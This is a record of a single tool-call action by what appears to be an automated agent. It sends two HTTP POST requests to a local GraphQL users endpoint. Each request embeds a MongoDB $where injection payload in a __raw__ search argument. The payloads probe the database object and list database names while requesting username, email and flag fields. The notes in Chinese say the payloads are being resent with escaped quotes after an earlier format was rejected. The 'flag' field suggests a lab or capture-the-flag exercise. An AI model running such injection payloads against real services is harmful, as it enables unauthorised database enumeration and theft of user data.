# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"where_typeof_db_esc","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"__raw__\\\\\\\":{\\\\\\\"$where\\\\\\\":\\\\\\\"throw typeof db\\\\\\\"}}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":15,"url":"http://127.0.0.1:5003/api/users"},"reason":"用转义双引号格式重发 $where throw typeof db（block string 被 GraphQL 拒绝）","tool_name":"do_http_request"},{"identifier":"where_db_names_esc","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"__raw__\\\\\\\":{\\\\\\\"$where\\\\\\\":\\\\\\\"throw db.getMongo().getDBNames()\\\\\\\"}}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":15,"url":"http://127.0.0.1:5003/api/users"},"reason":"重发 $where throw db.getMongo().getDBNames()","tool_name":"do_http_request"}],"identifier":"where_db_retry_escaped"}
```

